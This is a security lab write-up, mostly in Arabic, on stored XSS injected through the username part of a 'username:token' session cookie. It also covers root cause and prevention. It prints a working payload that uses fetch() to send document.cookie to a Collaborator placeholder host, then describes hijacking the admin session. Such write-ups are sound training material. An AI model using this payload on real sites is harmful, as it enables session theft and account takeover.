```
# Stored XSS via Non-standard Data Structure (Session Cookie)

## Overview

الثغرة تحدث عندما يقوم التطبيق باستخدام جزء من قيمة Cookie كـ Input بدون عمل Sanitization أو Output Encoding مناسب.

في هذا اللاب كانت الـ session cookie تحتوي على:
```

username:token

```

مثال:
```

session=wiener:<session>

```

التطبيق كان يتعامل مع الجزء الأول من الـ Cookie (username) كقيمة قابلة للتحكم ويعرضها داخل الصفحة بدون حماية.

---

# Vulnerability Type

- Stored Cross-Site Scripting (Stored XSS)
- Session Hijacking
- Non-standard Data Structure Injection

---

# Discovery

## Analyze Cookie Structure

لاحظنا أن الـ Cookie ليست مجرد Token:
```

username:session_token

```

وجود:
```

:

```

يشير إلى أن التطبيق قد يقسم القيمة إلى جزئين:
```

username  
+  
token

```

وهذا يعني أن كل جزء يمكن أن يكون Attack Surface مستقل.

---

## Find Injection Point

استخدمنا Burp Scanner:
```

Burp Scanner  
↓  
Scan selected insertion point

```

على الجزء:
```

username

```

داخل:
```

Cookie: session=wiener:token

```

Burp اكتشف:
```

Stored XSS

````

---

# Exploitation

## 1. Inject XSS Payload

تم استبدال قيمة username بـ:

```javascript
'"><svg/onload=fetch(`//COLLABORATOR-ID/${encodeURIComponent(document.cookie)}`)>
````

مع الحفاظ على الجزء الثاني من الـ Cookie:

```
:session-token
```

أصبح شكل الـ Cookie:

```
session=<XSS Payload>:token
```

---

## 2. Trigger XSS

عند زيارة الضحية (Admin) للصفحة:

1. التطبيق يعرض قيمة username.
2. القيمة تدخل داخل HTML بدون حماية.
3. المتصفح يفسرها كـ HTML/JavaScript.
4. يتم تنفيذ الـ XSS Payload.

---

## 3. Cookie Exfiltration

استخدمنا:

```
document.cookie
```

للحصول على Session Cookie الخاصة بالضحية.

ثم تم إرسالها إلى:

```
Burp Collaborator
```

باستخدام:

```
fetch()
```

---

## 4. Account Takeover

بعد الحصول على Cookie الأدمن:

```
session=admin:token
```

تم استبدال Cookie الخاصة بنا بها.

ثم:

```
/admin
```

وأصبح لدينا صلاحيات Admin.

---

# Root Cause

المشكلة الأساسية:

- استخدام بيانات يمكن للمستخدم التحكم بها داخل HTML.
- عدم عمل Output Encoding.
- تخزين بيانات المستخدم مع بيانات الـ Authentication.
- تصميم Session غير آمن.

---

# Impact

يمكن للمهاجم:

- تنفيذ JavaScript داخل متصفح الضحية.
- سرقة Session Cookies.
- انتحال هوية المستخدم.
- الوصول إلى حسابات Admin.
- تنفيذ عمليات بصلاحيات الضحية.

---

# Prevention

## 1. Output Encoding

أي بيانات من المستخدم يجب عمل Encoding لها قبل عرضها:

```
<  → &lt;
>  → &gt;
"  → &quot;
'  → &#x27;
```

---

## 2. Secure Session Design

لا تخزن:

```
username:token
```

داخل Cookie قابلة للتعديل.

الأفضل:

```
session_id=random_value
```

والبيانات تكون محفوظة Server Side.

---

## 3. Cookie Security

استخدام:

```
HttpOnly
Secure
SameSite
```

لتقليل خطر سرقة الـ Session.

---

# Key Lessons

- Burp Scanner يساعد في تحديد مكان الثغرة، لكنه يحتاج Manual Exploitation.
- لا تفترض أن الـ Cookie مجرد Token.
- أي جزء داخل Data Structure يمكن أن يكون Input.
- Stored XSS أخطر من Reflected XSS لأنها تنتظر تنفيذها عند الضحية.
- Blind XSS يمكن اكتشافها باستخدام Burp Collaborator.

---

# Essential Skills Learned

## Burp Scanner

- Scan selected insertion point
- Targeted scanning
- استخدام Scanner لاكتشاف نقاط الإدخال المخفية

## Cookies Analysis

- فهم تركيب الـ Cookies
- اكتشاف Non-standard Data Structures
- تحليل إمكانية التحكم في أجزاء من القيمة

## XSS

- Stored XSS
- HTML Injection
- Payload Construction
- Cookie Exfiltration

## Burp Collaborator

- اكتشاف Blind XSS
- استقبال callbacks من الضحية
- استخراج البيانات من التفاعل الخارجي

## Session Security

- Session Hijacking
- Cookie Theft
- Account Takeover